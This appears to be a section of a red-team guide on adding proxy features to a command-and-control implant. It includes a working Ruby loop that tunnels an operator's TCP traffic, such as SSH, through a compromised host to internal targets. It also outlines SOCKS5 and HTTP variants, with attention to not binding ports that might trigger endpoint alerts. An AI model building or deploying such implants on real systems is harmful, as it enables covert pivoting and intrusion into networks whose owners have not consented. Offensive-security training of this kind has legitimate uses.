## Proxies

With File Explorers, we showed how we can leverage task_io to send and recieve data piped to and from open file handles. Proxies are very similar, but instead of using file handles as the end of our data pipe, we will use network sockets. While File Explorers only required us to move data in a single direction, Proxies will require that we account for duplex communication. There are several common Proxy types we might want to utiliize on an operation:

- TCP Proxy - Similar to using `ssh -L`. Target a specifc device on a specfic port.
- SOCK Proxy - Similar to using `ssh -D`. Set up a generic proxy for multiple targets and ports.
- HTTP Proxy - Route traffic just for web services.

### TCP Proxy

To access a single target system, no a single taget port, we can use task_io to perform TCP call and response operations. Because we are forwarding data to a single open TCP Socket, this technique is limited to a single a single connection from the operator, and is not suitable for target protocols like HTTP, which often require multiple (often simultanious) TCP sessions. However, it works well for protocols like SSH, that utilize an open TCP connection for I/O.

Example TCP Proxy Execution Loop
```ruby

require 'socket'
@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    puts task
    task_id = task.split(':')[0]
    host = task.split(':')[1]
    port = task.split(':')[2]
    output = nil
    loop do
      command = @channel.task_io("#{task_id}:get_command")
      if command == "close" then
        break
      elsif command == "connect" then
        s = TCPSocket.new host, port
        loop do
          if output != nil then
            chunk = @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
            output = nil
          else
            chunk = @channel.task_io("#{task_id}:#{Base64.encode64('')}")
          end
          if chunk.length != 0 then
            input = Base64.decode64(chunk)
            if input.to_s == 'close' then
              puts "closing"
              break
            end
            s.send(input, 0)
          else
            output = s.recv_nonblock(0xFFFF) rescue nil
          end
        end
      end
      sleep @interval
    end
  end
  sleep @interval
end
```

Note that we need to use task_io to first account for events like our "incoming" connection, when the operator sends data to the proxy port on the C2 Server, and gracefully closing the TCP send and recieve loop. If, for example, we want to target SSH on a target host through our TCP proxy:

- The operator initiates a task to connect to the target host on port 22.
- The Implant starts checking task_io for a signal to connect.
- The operator uses SSH to connect to the local proxy port on the C2 Server.
- The C2 Server signals to the Implant to initiate the TCP connection to the target.
- The Implant loops data send/recieve until it recieves a signal to close the socket.

To account for protocols that return data upon client connections, the Implant is designed to wait until the C2 Server has an established TCP session on the proxy port. Otherwise, we would have nowhere to send the first chunk of response data.

### Socks Proxy

To establish multiple connections, to multiple hosts/ports through a single proxy, it is best to implement a Socks5 proxy Implant. To achieve this, we have a couple of options:

- Use a Socks5 library to bind a local port on the Implant host, and TCP proxy that port.
- Modify a Socks5 library to use task_io instead of binding a port

The first option is the simplest. If we can find a Socks5 library for our Implant's language, then we just need to add a few lines to our TCP proxy implant to include the library, instantiate a Socks5 proxy, and proxy our data to/from the Socks5 local port. The only downside of this approach is that it requires our Implant to bind a port. This event may trigger a prompt for a user to accept the Implant's request to bind the port. It could also be blocked by endpoint contols or even trigger an alert.

The second option, while it requires a lot more work, does not require the Implant to bind a local port. If you have never looked at Socks5 proxy code, you might be surprised to find that the protocol [specification](https://datatracker.ietf.org/doc/html/rfc1928) is actually pretty short. 

### HTTP(S) Proxy

For HTTP traffic, we can write Implants that have a task_io loop similar to a TCP proxy, to allow for multiple HTTP requests in sequence without closing the task. HTTP is a simple, text based protocol, so we just need to use task_io to get the HTTP headers for the next request, initiate the same request to the target HTTP service, and return the resulting data.

